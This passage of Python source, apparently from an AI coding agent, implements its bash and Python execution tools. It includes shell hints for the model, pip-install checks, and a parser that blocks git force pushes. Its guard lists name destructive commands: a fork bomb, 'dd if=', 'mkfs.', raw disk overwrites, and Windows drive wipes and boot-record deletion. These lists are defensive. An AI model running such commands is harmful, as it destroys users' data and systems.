"""Tool handlers: execution tools (bash/python/tests/install/background) (part of tools/handlers, extracted from tools/handlers.py)."""

from __future__ import annotations

from pathlib import Path
from utils.file import _inline_check_workspace, _is_junction, _is_protected_path, is_secret_path
from utils.tool import with_test_status
from tools.errors import tool_error_response as _tool_error_response
import asyncio
import glob
import os
import re
import shutil
import stat
import sys
import time

_BASH_BIN = shutil.which("bash") or "/bin/sh"  # X6 (audit r2): bash-less distros
_WIN_BASH_CACHE: str | None = None


def _windows_bash_path() -> str:
    """RUN-BASH-SHELL FIX (2026-10-07): small coder models emit POSIX bash
    (`npm run dev ... &`, /tmp paths, pipes) and powershell.exe chokes on
    every line (14 no-progress rounds in the live test run). Prefer the
    Git-for-Windows bash; explicitly avoid System32\bash.exe (WSL:
    different mounts, usually no npm)."""
    global _WIN_BASH_CACHE
    if _WIN_BASH_CACHE is not None:
        return _WIN_BASH_CACHE
    _cand = ""
    for _p in (r"C:\Program Files\Git\bin\bash.exe",
               r"C:\Program Files\Git\usr\bin\bash.exe",
               r"C:\Program Files (x86)\Git\bin\bash.exe"):
        if os.path.isfile(_p):
            _cand = _p
            break
    if not _cand:
        _w = shutil.which("bash")
        if _w and "system32" not in _w.lower():
            _cand = _w
    _WIN_BASH_CACHE = _cand
    return _cand


def _run_bash_shell_mode() -> str:
    # "auto" | "bash" | "powershell" (settings.run_bash_shell)
    #
    # POSIX-SHELL (2026-10-17): "powershell" is a WINDOWS mode. On a non-Windows
    # host the old code asked _windows_bash_path() (which only looks for
    # C:\Program Files\Git\... plus a `which bash`) and answered "powershell"
    # on a bash-less distro (Alpine: /bin/sh only) - the tool then reported a
    # shell that does not exist there. Execution was already correct
    # ([_BASH_BIN, "-c", cmd], _BASH_BIN falls back to /bin/sh); only the
    # label/hint lied. Unix always has a POSIX shell, so answer "bash".
    if sys.platform != "win32":
        return "bash"
    try:
        from core import state as _cs
        _m = str((_cs.settings or {}).get("run_bash_shell", "auto")).lower()
    except ImportError:
        _m = "auto"
    if _m == "bash" and not _windows_bash_path():
        # SHELL-FALLBACK (2026-10-16): a pinned "bash" without a Git Bash
        # install used to report "bash" while execution silently ran
        # powershell.exe - hint, error shell-name and actual shell disagreed
        # (same failure class as the PowerShell-into-bash loop, just on
        # machines without Git Bash).
        return "powershell"
    if _m in ("bash", "powershell"):
        return _m
    return "bash" if _windows_bash_path() else "powershell"


def shell_os_hint(shell_mode: str, platform: str) -> str:
    """SHELL-HINT (2026-10-15): guidance text for the shell run_bash will
    ACTUALLY use. The old hint claimed "Windows PowerShell" unconditionally
    while auto-mode runs Git Bash whenever it is installed - the model
    followed the prompt, sent PowerShell syntax into bash and looped on
    exit 2 (live: Test-Path / Write-Host). Kept here (import-light) so
    tests can exercise it without importing core.duo_runner."""
    if platform == "win32" and shell_mode == "bash":
        return (
            "\nRUNTIME SHELL: bash (Git Bash) on Windows. Use POSIX syntax in "
            "run_bash - ls, cat, grep, rm, cp, mv, sed, test -d, "
            "./script.sh; && and pipes work. PowerShell cmdlets "
            "(Get-ChildItem, Test-Path, Write-Host, Remove-Item, $env:) do "
            "NOT exist in this shell - translating them wastes a call.\n"
            "THIS MACHINE IS WINDOWS. Absolute file paths look like "
            "C:/Users/<name>/file.js. Paths like /Users/... are macOS and do "
            "NOT exist here; /c/Users/... is just Git Bash's spelling of "
            "C:/Users/.... Never 're-create' a file because a /Users/... "
            "path failed - list_dir or find_files first.\n"
            "Use forward slashes for paths (e.g. .venv/Scripts/python.exe, "
            "never unquoted backslashes like .venv\\Scripts\\python.exe).\n"
            "To open or verify a local HTML page use the browser tool "
            "(Playwright is pre-installed) - do NOT pip-install playwright "
            "or run browser downloads.\n"
            "Validate syntax with the RIGHT runtime: JS with "
            "'node --check file.js', Python with "
            "'python -m py_compile file.py'. Python's compile() on "
            "JavaScript ALWAYS fails and does not mean the JS is broken.\n"
        )
    if platform == "win32" and shell_mode == "powershell":
        return (
            "\nCRITICAL - Windows PowerShell. Use PowerShell-native commands in "
            "run_bash - NOT bash/Linux commands. Example mappings: "
            "'ls' -> 'Get-ChildItem', 'cat' -> 'Get-Content', 'rm' -> 'Remove-Item', "
            "'&&' -> '; if ($?) {'. Use PowerShell syntax ONLY.\n"
            "More PowerShell traps (2026-10-14, moved out of the run_bash schema): "
            "backticks are escape characters (JS template literals break); run code "
            "from files, not node/python -e one-liners with nested quotes; native "
            "tools can print progress to stderr and still succeed - check OUTPUT "
            "before retrying; add '-m 10' to curl health checks.\n"
            "THIS MACHINE IS WINDOWS. Absolute file paths look like "
            "C:\\Users\\<name>\\file.js. Paths like /Users/... are macOS and do "
            "NOT exist here. Never 're-create' a file because a /Users/... "
            "path failed - list_dir or find_files first.\n"
            "To open or verify a local HTML page use the browser tool "
            "(Playwright is pre-installed) - do NOT pip-install playwright "
            "or run browser downloads.\n"
        )
    if platform.startswith("linux") or platform == "darwin":
        return (
            "\nRUNTIME SHELL: bash/sh on Unix. Use bash commands in run_bash "
            "(ls, cat, grep, ...) - not PowerShell.\n"
            "Validate syntax with the RIGHT runtime: JS with "
            "'node --check file.js', Python with "
            "'python -m py_compile file.py'. Python's compile() on "
            "JavaScript ALWAYS fails and does not mean the JS is broken.\n"
        )
    return ""
import tempfile

from . import _shared


_PIP_INSTALL_SEG_RE = re.compile(
    r"^\s*(?:\w+=\S+\s+)*(?:pip3?(?:\.exe)?|(?:python3?|py)(?:\.exe)?\s+-m\s+pip|uv(?:\.exe)?\s+pip)\s+install\b",
    re.IGNORECASE,
)
_EXPLICIT_VENV_FLAG_RE = re.compile(
    r"(?:--python\s+['\"]?(?:\.?[/\\])?(?:\.venv|venv)\b|--target\s+|-t\s+)",
    re.IGNORECASE,
)
_CREATES_VENV_RE = re.compile(
    r"\b(?:python3?|py|uv)(?:\.exe)?\s+(?:-m\s+venv|venv)\b",
    re.IGNORECASE,
)
_ACTIVATES_VENV_RE = re.compile(
    r"(?:^|\s)(?:source|\.)\s+['\"]?(?:\.?[/\\])?(?:\.venv|venv)[/\\](?:Scripts|bin)[/\\]activate\b",
    re.IGNORECASE,
)
from ._win_shims import (
    _POSIX_DRIVE_PATH_RE,  # noqa: F401 (re-export)
    _POSIX_TMP_PATH_RE,  # noqa: F401 (re-export)
    _SEARCH_NO_MATCH_VERBS,
    _SEARCH_OR_AWK_VERBS,  # noqa: F401 (re-export)
    _SED_AWK_VERBS,  # noqa: F401 (re-export)
    _WIN_BASH_VENV_PATH_RE,  # noqa: F401 (re-export)
    _WIN_NATIVE_DEV_NULL_RE,  # noqa: F401 (re-export)
    _WIN_NATIVE_DEV_NULL_VERBS,  # noqa: F401 (re-export)
    _build_win_shell_cmd,
    _command_verb_before,  # noqa: F401 (re-export)
    _extract_cmd_verb,
    _format_timeout_partial,
    _has_unquoted_token,
    _iter_ps_unquoted,  # noqa: F401 (re-export)
    _normalize_win_bash_venv_paths,
    _parse_shim_tokens,
    _parse_shim_tokens_quoted,
    _rewrite_posix_drive_paths,  # noqa: F401 (re-export)
    _rewrite_win_native_dev_null,
    _rewrite_win_tmp_paths,
    _should_rewrite_posix_drive,
    _split_shim_args,
    _split_shim_args_quoted,
    _split_unquoted_and,
    _tail_slice,
)


def _is_search_no_match(cmd: str, returncode: int, stdout: str, stderr: str) -> bool:
    """Return True when a standalone grep/rg command exited 1 strictly with 0 matches."""
    if returncode != 1 or (stdout or "").strip() or (stderr or "").strip():
        return False
    s = str(cmd or "")
    quote: str | None = None
    last_pipe_start = 0
    i = 0
    n = len(s)
    while i < n:
        ch = s[i]
        if quote is None:
            if ch == "\\" and i + 1 < n:
                i += 2
                continue
            if ch in ("'", '"'):
                quote = ch
                i += 1
                continue
            if ch == "&":
                # Allow fd redirections like 2>&1 or &>file inside a single grep command
                if i > 0 and s[i - 1] == ">":
                    i += 1
                    continue
                if i + 1 < n and s[i + 1] == ">":
                    i += 2
                    continue
                return False
            if ch in ";\n\r":
                return False
            if s.startswith("||", i):
                return False
            if ch == "|":
                last_pipe_start = i + 1
                i += 1
                continue
            i += 1
        elif quote == "'":
            if ch == "'":
                quote = None
            i += 1
        else:
            if ch == "\\" and i + 1 < n:
                i += 2
                continue
            if ch == '"':
                quote = None
            i += 1

    last_seg = s[last_pipe_start:].strip()
    if not last_seg:
        return False
    return _extract_cmd_verb(last_seg) in _SEARCH_NO_MATCH_VERBS




_UV_PIP_INSTALL_SEG_RE = re.compile(
    r"^\s*(?:\w+=\S+\s+)*uv(?:\.exe)?\s+pip\s+install\b",
    re.IGNORECASE,
)


def _is_unscoped_pip_install(cmd: str, workspace: Path | None) -> bool:
    """Return True if *cmd* runs pip install without a workspace .venv present."""
    from infra.child_env import workspace_venv_python
    if workspace_venv_python(workspace) is not None:
        return False
    _creates_venv = False
    _activates_venv = False
    for seg in re.split(r"&&|\|\||[;\n|]", str(cmd or "")):
        if _CREATES_VENV_RE.search(seg):
            _creates_venv = True
        if _ACTIVATES_VENV_RE.search(seg):
            _activates_venv = True
        if (
            _PIP_INSTALL_SEG_RE.match(seg)
            and not _EXPLICIT_VENV_FLAG_RE.search(seg)
            and not (_creates_venv and (_activates_venv or _UV_PIP_INSTALL_SEG_RE.match(seg)))
        ):
            return True
    return False


def _tool_env_with_python(workspace: Path | None = None) -> dict:
    """Child env for tool runs: workspace .venv -> real system Python -> engine venv fallback."""
    from infra.child_env import tool_env as _tool_env
    return _tool_env(workspace=workspace)

_DANGEROUS_PATTERNS = [
    "dd if=", "mkfs.", ":(){ :|:& };:",
    "> /dev/sda", "> /dev/nvme", "> /dev/hda",
]

_INSTALL_CMDS = {
    "npm":      "npm install {pkgs}",
    # Use the active interpreter (python on PATH / venv) — a bare `pip` can
    # point at a broken/removed Python (e.g. leftover Python311\Scripts\pip.exe)
    # that exits 1 silently on Windows.
    "pip":      "python -m pip install {pkgs}",
    "cargo":    "cargo add {pkgs}",
    "go":       "go get {pkgs}",
    "dotnet":   "dotnet add package {pkgs}",
    "composer": "composer require {pkgs}",
}

_PKG_RE = re.compile(r"[A-Za-z0-9@/._~+=,\- ]+")  # H-audit: < > are PowerShell redirects

# PIP-SOURCE-BUILD (2026-10-17): markers that mean "pip has no wheel for this
# Python and is building from source". Shared by install_package and run_bash.
_PIP_SOURCE_BUILD_MARKERS = (
    "Building wheel for", "Preparing metadata", "config_win.py",
    "Getting requirements to build wheel", "Installing build dependencies",
    "Failed building wheel", "pyproject_hooks",
    "metadata-generation-failed", "subprocess-exited-with-error",
    "Microsoft Visual C++", "error: command", "No module named 'setuptools'",
)

_PIP_INSTALL_RX = re.compile(
    r"(?:^|[\s;&|(])(?:(?:\"[^\"]*python[^\"]*\"|'[^']*python[^']*'|\S*python\S*)\s+-m\s+)?pip3?(?:\.exe)?\s+install\s+(.+)",
    re.IGNORECASE,
)


def _pip_packages_from_cmd(cmd: str) -> str:
    """Package list of a `pip install ...` command ('' when it is not one)."""
    m = _PIP_INSTALL_RX.search(str(cmd or ""))
    if not m:
        return ""
    _tail = m.group(1).strip()
    # a requirements-file install is not a single package name - no hint
    if re.search(r"(^|\s)(-r|--requirement)\b", _tail):
        return ""
    # drop chained commands, redirections/pipes and flags; keep the package-ish tokens
    _tail = re.split(r"\s*(?:&&|\|\||;|\||2>&1|>|<)", _tail, maxsplit=1)[0].strip()
    _pkgs = [t for t in _tail.split() if not t.startswith("-")]
    return " ".join(_pkgs[:6])


def _pip_source_build_hint(packages: str, venv_py: str = "") -> str:
    """The actionable "no wheel for this Python" hint, shared by both paths."""
    _py = venv_py or "python"
    _pkgs = packages or "<package>"
    return (
        "\n\n[HINT] pip fell back to building from SOURCE - this package has no "
        "prebuilt wheel for your venv's Python version (e.g. pygame on 3.14). "
        "Do NOT retry the same install. Try, in this order:\n"
        f"  1. prove there is no wheel: run_bash(cmd='\"{_py}\" -m pip install "
        f"--only-binary=:all: {_pkgs} 2>&1') - a fast, clear 'no matching "
        "distribution' is the answer, not a compiler wall\n"
        "  2. a wheel-distributed variant (pygame -> 'pygame-ce') or a pure-python "
        "alternative\n"
        "  3. recreate the venv with a Python version that ships wheels for this "
        "package (run_bash: '<that python> -m venv .venv')"
    )

_WIN_DANGEROUS_PATTERNS = [
    "remove-item -recurse -force c:\\", "remove-item -recurse -force c:/",
    "rd /s /q c:\\", "rd /s /q c:/",
    "del /f /s /q c:\\", "del /f /s /q c:/",
    "cipher /w",
    "\\\\.\\physicaldrive", "bootrec /fixmbr", "bcdedit /delete",
]


async def _inline_tool_run_python(args: dict, workspace: Path, _workspace_lock: str | None) -> str:
    code = args.get("code", "")
    fname = None
    bench_cmd = None
    try:
        # BENCH-CONTAINER: run snippets in the task image, like run_bash.
        # The temp file lives in the bind-mounted workspace so the container
        # sees the same bytes; no mapping -> normal host Python below.
        try:
            from tools.bench_container import bash_argv as _bench_bash_argv
            if _bench_bash_argv("true", workspace) is not None:
                _fd, _tmp = tempfile.mkstemp(suffix=".py", dir=workspace)
                os.close(_fd)
                fname = Path(_tmp)
                fname.write_text(code, encoding="utf-8")
                bench_cmd = _bench_bash_argv(f"python3 {fname.name}", workspace)
        except (ImportError, OSError, ValueError):
            bench_cmd = None

        if fname is None:
            def _write_temp_python() -> str:
                with tempfile.NamedTemporaryFile(mode="w", suffix=".py", delete=False, encoding="utf-8") as f:
                    f.write(code)
                    return f.name

            fname = await asyncio.to_thread(_write_temp_python)
        # 3-tier resolution (same as run_bash and Python LSP):
        # workspace .venv -> real system Python -> engine venv fallback.
        from infra.child_env import resolve_workspace_python as _resolve_ws_py
        _resolved_py = _resolve_ws_py(workspace)
        _py_cmd = str(_resolved_py) if _resolved_py is not None else (
            sys.executable or ("python" if sys.platform == "win32" else "python3"))
        # UTF-8 child IO (2026-09-18): without this, child Python on Windows
        # pipes stdout through cp1252 and ANY non-ASCII print (✓/✗, umlauts)
        # raises UnicodeEncodeError inside the snippet — the code crashed on
        # a cosmetic character, not on its logic.
        _env = _tool_env_with_python(workspace)
        _ws_path = Path(workspace)
        _py_parts = [str(_ws_path)]
        if (_ws_path / "src").is_dir():
            _py_parts.insert(0, str(_ws_path / "src"))
        if _env.get("PYTHONPATH"):
            _py_parts.append(_env["PYTHONPATH"])
        _env["PYTHONPATH"] = os.pathsep.join(_py_parts)
        _py_argv = list(bench_cmd) if bench_cmd else [_py_cmd, str(fname)]
        _py_timeout = 60 if bench_cmd else 45
        stdout_raw, stderr_raw, _rc, _timed_out = await _stream_proc(
            _py_argv, _py_timeout, str(workspace), _env, line_cap=300
        )
        if _timed_out:
            _py_partial_out, _py_partial_err, _py_partial_msg = _format_timeout_partial(
                stdout_raw, stderr_raw
            )
            return _tool_error_response(
                "RUN_PYTHON_TIMEOUT",
                "Python execution timed out." + _py_partial_msg,
                tool="run_python",
                details={
                    "timeout_s": int(_py_timeout),
                },
            )
        stdout = stdout_raw.replace("\r\n", "\n").replace("\r", "").strip()
        stderr = stderr_raw.replace("\r\n", "\n").replace("\r", "").strip()
        if stderr and not stdout:
            return _tool_error_response(
                "RUN_PYTHON_EXEC_ERROR",
                "Python snippet failed.",
                tool="run_python" ,
                details={"stderr": stderr[:2000]})
        result = stdout
        if stderr:
            result += f"\n[stderr]: {stderr[:1000]}"
        # EXIT-CODE-MARKER (2026-09-13): non-empty output previously swallowed
        # a non-zero exit entirely — the verify gates saw success. Append the
        # same marker run_bash uses, as the LAST line.
        if result:
            _capped = (
                result[:2200] + "\n...[truncated]...\n" + result[-1700:]
                if len(result) > 4000
                else result
            )
            if _rc != 0:
                return _tool_error_response(
                    "RUN_PYTHON_EXEC_ERROR",
                    f"Python snippet exited with code {_rc}.\n{_capped}\n[exit code: {_rc}]",
                    tool="run_python",
                    details={
                        "exit_code": int(_rc),
                    },
                )
            return f"{_capped}\n[exit code: 0]"
        if _rc == 0:
            return "[run_python: executed successfully — no output produced]"
        return _tool_error_response(
            "RUN_PYTHON_FAILED",
            f"Script exited with code {_rc} and no output. "
            "Check for silent exceptions or import errors.",
            tool="run_python")
    except Exception as e:
        return _tool_error_response(
            "RUN_PYTHON_FAILED",
            f"run_python failed: {e}",
            tool="run_python" )
    finally:
        if fname:
            try:
                await asyncio.to_thread(os.unlink, fname)
            except OSError:
                pass


# Best effort: also inside `bash -c '...'`, `$(...)` and with a path to git.
_ENV_ASSIGN_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")
_CMD_SUBST_RE = re.compile(r"\$\(([^()]+)\)|`([^`]+)`")
_GIT_GLOBAL_VAL_OPTS = frozenset({
    "-c", "-C", "--git-dir", "--work-tree", "--namespace",
    "--super-prefix", "--exec-path", "--config-env",
})
# git push options whose value is the next word
_GIT_PUSH_VAL_OPTS = frozenset({"--push-option", "--repo", "--receive-pack", "--exec"})
_POWERSHELL_BINS = frozenset({"pwsh", "powershell"})
_SUBSHELL_BINS = frozenset({"bash", "sh", "zsh", "dash", "ksh", "cmd"}) | _POWERSHELL_BINS
_EVAL_BINS = frozenset({"eval", "iex", "invoke-expression"})
# Any flag that may carry a command: -c, -lc, -ec, -Command, /c, //c (Git Bash).
_SUBSHELL_CMD_FLAG_RE = re.compile(r"-[a-z]*c[a-z]*|//?[ck]", re.IGNORECASE)
# Words that can stand before the real command.
_SHELL_KEYWORDS = frozenset({"then", "do", "else", "elif", "if", "while", "until", "!", "{", "$"})
_WRAPPER_VAL_OPTS: dict[str, frozenset[str]] = {
    "env": frozenset({"-u", "--unset", "-C", "--chdir"}),
    "command": frozenset(), "exec": frozenset({"-a"}), "nohup": frozenset(),
    "time": frozenset(), "winpty": frozenset(),
    "sudo": frozenset({"-u", "-g", "-C", "-h", "-p", "-r", "-t"}),
    "nice": frozenset({"-n"}), "timeout": frozenset({"-s", "-k"}),
    "xargs": frozenset({"-n", "-P", "-I", "-L", "-d", "-s", "-a", "-E"}),
}


# One shell token: separator (a newline ends a command too), redirection,
# blank, comment, or a word made of quoted and plain parts. A stray quote
# counts as a plain character, so it cannot hide the commands after it.
_SHELL_TOKEN_RE = re.compile(
    r"(?P<sep>[;&|()\n]+)"
    r"|(?P<redir>(?:(?<![^\s;&|()])(?:\d+|&))?[<>]+(?:&\d+|&-)?)"
    r"|(?P<skip>[ \t\r]+|(?<![^\s;&|()])#[^\n]*)"
    r"|(?P<word>(?:\\.|\"(?:\\.|[^\"\\])*\"|'[^']*'|[^\s;&|()<>\"'\\]|[\"'\\])+)",
    re.DOTALL)
_HERE_STRING = "<<<"
_BIN_SUFFIX_RE = re.compile(r"\.(?:exe|cmd|bat|com)$")
_CMD_ATTACHED_RE = re.compile(r"//?[ck](.+)", re.IGNORECASE | re.DOTALL)
_QUOTED_PART_RE = re.compile(r"\"((?:\\.|[^\"\\])*)\"|'([^']*)'", re.DOTALL)
_DBLQUOTE_ESCAPE_RE = re.compile(r'\\(["\\`$])')
_LINE_CONTINUATION_RE = re.compile(r"\\\r?\n")
# cmd and PowerShell continue a line this way; for bash the line just ends.
_FOREIGN_CONTINUATION_RE = re.compile(r"[`^]\r?\n")


def _tokenize_shell_segments(text: str) -> list[list[str]]:
    """Split a shell text into commands, each a list of unquoted words."""
    segs: list[list[str]] = [[]]
    skip_redir_target = False
    for m in _SHELL_TOKEN_RE.finditer(_LINE_CONTINUATION_RE.sub("", text)):
        grp = m.lastgroup
        if grp == "sep":
            segs.append([])
            skip_redir_target = False
        elif grp == "redir":
            tok = m.group()
            if tok == _HERE_STRING:  # its word is input, for a shell a command
                segs[-1].append(tok)
                continue
            skip_redir_target = not (tok.endswith("&-") or re.search(r"&\d+$", tok) is not None)
        elif grp == "word":
            if skip_redir_target:
                skip_redir_target = False
                continue
            segs[-1].append(_QUOTED_PART_RE.sub(
                lambda q: _DBLQUOTE_ESCAPE_RE.sub(r"\1", q.group(1))
                if q.group(1) is not None else q.group(2), m.group()))
    return [s for s in segs if s]


def _cmd_basename(tok: str) -> str:
    if tok.replace("\\", "").lower() == "git":  # g\it is git in a POSIX shell
        return "git"
    name = tok.strip("\"'`").rsplit("/", 1)[-1].rsplit("\\", 1)[-1].lower()
    return _BIN_SUFFIX_RE.sub("", name)


def _is_force_push(args: list[str]) -> bool:
    """The words after `git push`: -f (also in a cluster like -4fu), --force*,
    --mirror (git accepts it shortened) or a +refspec."""
    skip_value = after_ddash = False
    for raw in args:
        arg = raw.replace("\\", "")
        if skip_value:
            skip_value = False
        elif arg == "--":
            after_ddash = True
        elif arg.startswith("+") and len(arg) > 1:
            return True
        elif after_ddash or not arg.startswith("-"):
            continue
        elif arg.startswith("--"):
            low = arg.lower()
            if low.startswith("--force") or "--mirror".startswith(low):
                return True
            skip_value = low in _GIT_PUSH_VAL_OPTS
        else:
            flags, push_option, value = arg[1:].partition("o")  # -o takes the rest or the next word
            if "f" in flags:
                return True
            skip_value = bool(push_option) and not value
    return False


def _after_options(words: list[str]) -> list[str]:
    """Without leading options: bash -c -- "...", eval -- "..."."""
    while words and words[0].startswith("-"):
        words = words[1:]
    return words


def _subshell_commands(bn: str, args: list[str]) -> list[list[str]]:
    """Word lists that the shell *bn* called with *args* would run. Every
    candidate counts: in `-exec bypass -c ...` the first flag is not it."""
    found = []
    for k, word in enumerate(args):
        rest = args[k + 1:]
        attached = _CMD_ATTACHED_RE.fullmatch(word) if bn == "cmd" else None
        if word == _HERE_STRING:
            found.append(rest[:1])
        elif attached:  # cmd /c"git push"
            found.append([attached.group(1), *rest])
        elif _SUBSHELL_CMD_FLAG_RE.fullmatch(word):
            found.append(_after_options(rest))
        elif k == 0 and not word.startswith(("-", "+", "/") if bn == "cmd" else ("-", "+")):
            # powershell "git push"; for the others a script with its own arguments
            if bn in _POWERSHELL_BINS:
                found.append(args)
            break
    return found


def _detect_bash_git_push(cmd: str, _depth: int = 0) -> tuple[bool, bool]:
    """Return (is_git_push, is_force_push) for a shell command string."""
    text = str(cmd or "")
    if not text.strip() or _depth > 4:
        return False, False
    is_push = is_force = False

    def _inner(command: str) -> None:
        nonlocal is_push, is_force
        sp, sf = _detect_bash_git_push(command, _depth + 1)
        is_push, is_force = is_push or sp, is_force or sf

    # A substitution runs its own command and is one word of the outer one:
    # `git push origin $(git branch --show-current) --force`.
    flat = text
    while m := _CMD_SUBST_RE.search(flat):
        _inner(m.group(1) or m.group(2))
        flat = flat[:m.start()] + "_" + flat[m.end():]

    segments = _tokenize_shell_segments(text)
    if flat != text:
        segments += _tokenize_shell_segments(flat)
    if _FOREIGN_CONTINUATION_RE.search(text):
        segments += _tokenize_shell_segments(_FOREIGN_CONTINUATION_RE.sub("", text))
    for seg in segments:
        i, n = 0, len(seg)
        while i < n:
            if _ENV_ASSIGN_RE.match(seg[i]) or seg[i] in _SHELL_KEYWORDS:
                i += 1
                continue
            if seg[i] == _HERE_STRING:
                i += 2
                continue
            bn = _cmd_basename(seg[i])
            if bn not in _WRAPPER_VAL_OPTS:
                break
            val_opts = _WRAPPER_VAL_OPTS[bn]
            i += 1
            while i < n and (seg[i].startswith("-") or (bn == "env" and _ENV_ASSIGN_RE.match(seg[i]))):
                i += 2 if (seg[i] in val_opts and i + 1 < n) else 1
            if bn == "timeout" and i < n and re.match(r"^[0-9]+(?:\.[0-9]+)?[smhd]?$", seg[i]):
                i += 1
        if i >= n:
            continue
        bn = _cmd_basename(seg[i])
        if bn in _EVAL_BINS or bn in _SUBSHELL_BINS:
            args = seg[i + 1:]
            for words in [_after_options(args)] if bn in _EVAL_BINS else _subshell_commands(bn, args):
                _inner(" ".join(words))
            continue
        if bn != "git":
            if re.search(r"\s", seg[i]):  # env -S "git push"
                _inner(" ".join(seg[i:]))
            continue
        j = i + 1
        while j < n and seg[j].startswith("-"):
            j += 2 if seg[j] in _GIT_GLOBAL_VAL_OPTS else 1
        if j < n and seg[j].replace("\\", "").lower() == "push":
            is_push = True
            is_force = is_force or _is_force_push(seg[j + 1:])
    return is_push, is_force


def _bash_git_push_block_error(cmd: str, tool: str, code: str) -> str | None:
    is_push, is_force = _detect_bash_git_push(cmd)
    if is_force:
        return _tool_error_response(
            code, "Force push (git push --force / -f) is never allowed.",
            tool=tool, details={"cmd": cmd[:400]})
    if is_push:
        from tools.handlers.git_tools import _current_push_policy
        if _current_push_policy() == "off":
            return _tool_error_response(
                code, "Autonomous git push is disabled (Git Integration -> Model Permissions = Never).",
                tool=tool, details={"cmd": cmd[:400]})
    return None


async def _inline_tool_run_bash(args: dict, workspace: Path, _workspace_lock: str | None) -> str:
    cmd = str((args or {}).get("cmd", "") or "")
    if not cmd.strip():
        return _tool_error_response(
            "INVALID_ARGUMENT",
            "run_bash requires a non-empty 'cmd' string.",
            tool="run_bash",
        )
    _bl_hit = _bash_blocklisted(cmd)
    if _bl_hit is not None:
        return _tool_error_response(
            "RUN_BASH_BLOCKED",
            f"Command blocked: dangerous pattern '{_bl_hit}' detected. Use safer alternatives.",
            tool="run_bash" , details={"cmd": cmd[:400]})
    if _push_err := _bash_git_push_block_error(cmd, "run_bash", "RUN_BASH_BLOCKED"):
        return _push_err
    # A3 (audit 2026-11-03): POSIX has no translation layer. This used to be
    # assigned only inside the win32 block below, so every POSIX run_bash read
    # an unbound name and died as RUN_BASH_EXEC_ERROR.
    _cmd_translated = cmd
    try:
        if sys.platform == "win32":
            _re_win = re
            from pathlib import Path as _WPath

            def _do_mkdir(dirs_resolved):
                _created, _errors = [], []
                for _d in dirs_resolved:
                    try:
                        _absd = _WPath(_d)
                        if not _absd.is_absolute():
                            _absd = workspace / _absd
                        if (werr := _inline_check_workspace(_absd, _workspace_lock, "run_bash")) is not None:
                            return werr
                        _absd.mkdir(parents=True, exist_ok=True)
                        _created.append(str(_d))
                    except Exception as _me:
                        _errors.append(f"{_d}: {_me}")
                if _errors:
                    return "[mkdir error]: " + "; ".join(_errors)
                n = len(_created)
                return f"[exit 0 - created {n} director{'y' if n == 1 else 'ies'}: {', '.join(_created)}]"

            # SHELL-CHAIN-GUARD (2026-10-26, live): the shims below split their
            # arguments on whitespace and act on EVERY token. A chained command
            # like `touch a.py && echo done` therefore created files named
            # "&&", "echo" and "done" in the workspace. Anything with a shell
            # operator is refused with instructions instead of half-run.
            # & covers && and the single-ampersand separator (both cmd and sh
            # chain with it). A newline starts a second command line, ^ is cmd's
            # escape character. Each of them used to reach the shims as a token
            # and became a file name.
            _SHELL_OPS = ("&", "|", ";", ">", "<", "`", "$(", "\n", "\r", "^")

            # Braces, variables and patterns are for the shell to read, if there is one.
            # Unquoted trailing comments are stripped so mkdir/touch still go through the shims.
            def _strip_unquoted_comment(s: str) -> str:
                in_sq = in_dq = esc = False
                for idx, ch in enumerate(s):
                    if esc:
                        esc = False
                    elif ch == "\\" and not in_sq:
                        esc = True
                    elif ch == "'" and not in_dq:
                        in_sq = not in_sq
                    elif ch == '"' and not in_sq:
                        in_dq = not in_dq
                    elif ch == "#" and not in_sq and not in_dq and (idx == 0 or s[idx - 1].isspace()):
                        return s[:idx].rstrip()
                return s.rstrip()

            def _strip_single_quoted(s: str) -> str:
                out: list[str] = []
                in_sq = in_dq = esc = False
                for ch in s:
                    if esc:
                        esc = False
                        if not in_sq:
                            out.append(ch)
                    elif ch == "\\" and not in_sq:
                        esc = True
                        out.append(ch)
                    elif ch == "'" and not in_dq:
                        in_sq = not in_sq
                    elif ch == '"' and not in_sq:
                        in_dq = not in_dq
                        out.append(ch)
                    elif not in_sq:
                        out.append(ch)
                return "".join(out)

            def _expand_brace_tok(tok: str, cap: int = 64) -> list[str] | None:
                m = re.search(r"\{([^{}]*)\}", tok)
                if not m:
                    return None if ("{" in tok or "}" in tok) else [tok]
                out: list[str] = []
                for alt in m.group(1).split(","):
                    sub = _expand_brace_tok(tok[:m.start()] + alt + tok[m.end():], cap)
                    if sub is None or len(out) + len(sub) > cap:
                        return None
                    out.extend(sub)
                return out

            _cmd_nocomment = _strip_unquoted_comment(cmd)
            _HAS_SHELL_CHAIN = any(op in _cmd_nocomment for op in _SHELL_OPS)
            _for_bash = re.search(r"[{$*?~]", _strip_single_quoted(_cmd_nocomment)) and _run_bash_shell_mode() == "bash" and _windows_bash_path()
            _mt_cmd = re.match(r"\s*(mkdir|touch)\s+(.*)", _cmd_nocomment)
            if _mt_cmd and not _HAS_SHELL_CHAIN and (_for_bash or _cmd_nocomment != cmd.rstrip()):
                _mt_args = _mt_cmd[2]
                _mt_err = f"[{_mt_cmd[1]} error]: write each relative workspace path out without '..', '~', '$' or absolute paths"
                if re.search(r"[~$]", _strip_single_quoted(_mt_args)):
                    return _mt_err
                _mt_toks = [t for t in _split_shim_args(_mt_args) if not t.startswith("-")]
                for _tok in _mt_toks:
                    _expanded = _expand_brace_tok(_tok)
                    if _expanded is None:
                        return _mt_err
                    for _cand in _expanded:
                        _cand_norm = _cand.replace("\\", "/")
                        if _cand_norm.startswith("/") or ".." in _cand_norm.split("/"):
                            return _mt_err
                        _chk_p = _WPath(_cand)
                        if not _chk_p.is_absolute():
                            _chk_p = workspace / _chk_p
                        if _inline_check_workspace(_chk_p, _workspace_lock, "run_bash") is not None:
                            return _mt_err
                        if is_secret_path(_chk_p, _workspace_lock) or _is_protected_path(_chk_p):
                            return f"[{_mt_cmd[1]} error]: path '{_cand}' is protected"
            _mkdir_match = not _for_bash and _re_win.match(r'mkdir\s+(.*)', _cmd_nocomment.strip(), _re_win.DOTALL)
            if _mkdir_match and not _HAS_SHELL_CHAIN:
                _raw_paths = _mkdir_match.group(1).strip()
                _, _mkdir_ops = _parse_shim_tokens(
                    _split_shim_args(_raw_paths), value_flags=("-m", "--mode")
                )
                if not _mkdir_ops:
                    return "[mkdir error]: no directory specified"
                _dirs = [_WPath(_d) for _d in _mkdir_ops]
                return await asyncio.to_thread(_do_mkdir, _dirs)

            _touch_match = not _for_bash and _re_win.match(r'touch\s+(.*)', _cmd_nocomment.strip(), _re_win.DOTALL)
